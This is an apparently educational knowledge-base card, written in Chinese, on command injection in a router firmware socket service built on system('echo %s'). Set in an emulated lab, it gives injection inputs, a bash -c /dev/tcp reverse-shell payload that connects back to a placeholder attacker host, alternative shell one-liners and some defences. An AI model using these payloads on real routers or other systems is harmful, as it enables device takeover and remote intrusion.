---
id: iot-socket-cmd-echo-system-command-injection-bash-c-reverse-shell
title: 路由器固件 socket 服务命令注入：system("echo %s") 用 ; 或 | 截断，无回显时用 bash -c 包 bash -i >& /dev/tcp 反弹 shell（绕过 /bin/sh 的 Bad fd number）
type: scenario
domain: iot
path: iot
technique: socket-service-system-echo-command-injection-bash-c-reverse-shell
tags:
- iot
- firmware
- command-injection
- router
- socket
- system
- reverse-shell
- bash
- dev-tcp
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1350
  verified_at: '2026-12-17T07:08:24+08:00'
  notes: 已对照原文与6张截图核对：socket_cmd 源码 snprintf("echo %s")→system 拼接、MIPS IDA 反汇编、123;ls 与 123|id 截断、无回显、直接 bash -i >& /dev/tcp 失败（Bad fd number）、bash -c 包装后反弹成功均与原文一致；原文未写受影响版本，未设；无 CVE。
url: /docs/iot/iot-socket-cmd-echo-system-command-injection-bash-c-reverse-shell/
draft: false
kb_aliases:
- 路由器命令注入
- socket_cmd 命令注入
- system echo 命令注入
- 固件 socket 服务命令注入
- bash -c 反弹 shell 绕过
- Bad fd number 绕过
- DVRF socket_cmd
---

## 一句话结论

路由器/固件里把网络输入拼进 `snprintf(endstr, ..., "echo %s", str); system(endstr);` 的服务存在命令注入：输入 `123;ls` 或 `123|id` 用 `;`/`|` 截断即可执行任意命令；命令回显在服务端看不到，需要反弹 shell；但直接注入 `bash -i >& /dev/tcp/IP/PORT 0>&1` 在 `/bin/sh`（dash）下会报 `Bad fd number` 失败，改用 `bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'` 包一层让 bash 解析 `/dev/tcp` 重定向即可成功弹回 shell。

## 原理

- **漏洞点**：服务先 socket → bind → listen → accept，然后在 while 循环里 `read(comm_fd, str, 200)` 读取客户端字符串，`snprintf(endstr, sizeof(endstr), "echo %s", str); system(endstr);`。`%s` 未做任何转义，`echo %s` 之后的 shell 元字符 `;`、`|` 会把输入截成多条命令：`system("echo 123;ls")`、`system("echo 123|id")` 都成立。
- **回显在服务端**：`system()` 的输出写到服务进程 stdout（设备终端/串口），不会回传 socket；客户端只能收到程序另外的 `snprintf("You sent me %s")` 回显。所以需要带外通道——通常直接反弹 shell。
- **为什么直接 `bash -i >& /dev/tcp/...` 失败**：`system()` 用 `/bin/sh` 执行命令，嵌入式 Linux 的 `/bin/sh` 常是 dash/busybox sh，不支持 bash 的 `/dev/tcp` 语法，且 `>& 文件` 在 sh 中非法：`sh: 1: bash -i >& /dev/tcp/IP/PORT 0>&1: not found`、`sh: 2: Syntax error: Bad fd number`。
- **bash -c 包装**：`123;bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'` 把整条 bash 语法作为参数交给 bash 自己解析（`/dev/tcp`、`>&` 都是 bash 特性），于是成功连回监听端。
- **IDA 对照**：MIPS 汇编里可看到 `snprintf(..., "echo %s", ...)` 调用后紧跟 `system(endstr)`（参数是栈上 snprintf 的格式化缓冲区）；注意 `snprintf` 有长度上限不会栈溢出（只有 `sprintf` 才会），所以这是命令注入而非溢出。
- **挖掘思路**：固件里绑定端口的服务（好比 httpd 绑 80）只要把网络输入送进 `system`/`popen` 一类函数就可能命令注入，可以对其监听端口做命令注入 fuzz。

## 触发条件

- 固件/程序把 socket/HTTP 等网络输入拼接进 `system()`/`popen()`（示例 `system("echo %s")`）。
- 可连到该服务监听的端口（无需认证）。
- 目标为嵌入式 Linux 且有 bash（供 `bash -c` + `/dev/tcp`）；若没有 bash 可换 python/perl/nc 等反弹方式。
- 攻击机可被目标反向连接（目标出站可达）。

## 利用步骤

1. 定位固件里绑定端口的服务（如 `socket_cmd`），IDA 中确认 `snprintf(..., "echo %s", ...)` 后接 `system(...)`。
2. 本地用 qemu-mipsel 运行：`./qemu-mipsel -L ./ ./pwnable/ShellCode_Required/socket_cmd 55555`（Binding to port 55555）。
3. `nc 127.0.0.1 55555` 连接，输入 `123;ls` / `123|id`，确认命令被执行（输出在服务端终端）。
4. 攻击机起监听：`nc -lvnp PORT`。
5. 发送 `1;bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'`。
6. 监听端收到反弹 shell（如 `id` 显示 uid=1000 用户）。
7. 若 bash 不可用，改用 python/perl/nc -e 等替代一行式。

## PoC

```text
# 服务端：qemu-mipsel 模拟 MIPS 固件程序
./qemu-mipsel -L ./ ./pwnable/ShellCode_Required/socket_cmd 55555
Binding to port 55555

# 客户端
$ nc 127.0.0.1 55555
Send me a string:123;ls
Send me a string:123|id

# 失败：/bin/sh 不支持 /dev/tcp 与 bash 的 >& 重定向语法
1;bash -i >& /dev/tcp/<IP>/55555 0>&1
sh: 1: bash -i >& /dev/tcp/<IP>/55555 0>&1: not found
sh: 2: Syntax error: Bad fd number

# 成功：bash -c 包装（重定向由 bash 解析）
1;bash -c 'bash -i >& /dev/tcp/<IP>/55555 0>&1'
```

## 变体与关联

- **反弹 shell 选型**：bash /dev/tcp、python socket、perl、php、nc -e 等一行式：[[pentest-c2-linux-reverse-shell-oneliner-interpreter-selection]]。
- **纯 Bash /dev/tcp 下载器**：[[pentest-c2-linux-dev-tcp-bash-http-downloader]]。
- **IoT 命令注入家族**：路由器 CGI/服务命令注入卡（如 [[iot-dlink-dir823g-cve-2019-7298-hnap1-echo-system-command-injection]] 等）。
- **固件仿真**：qemu-user 跑 MIPS 二进制（`-L ./` 指定库路径）。
- **截断符号**：除 `;`、`|` 外还可用 `&&`、`$()`、反引号、换行（`%0a`）等，按过滤条件选择。

## 检测与防御

- 网络输入白名单校验，不要拼进 `system()`；使用 `execv` 参数数组或转义。
- 固件限制出站连接；服务以最小权限（非 root）运行。
- 检测：端口服务收到含 `;`、`|`、`$(`、`/dev/tcp` 等特征输入；审计固件中 `system`/`popen` 调用点。
- 挖掘：对固件绑定的端口做命令注入 fuzz。
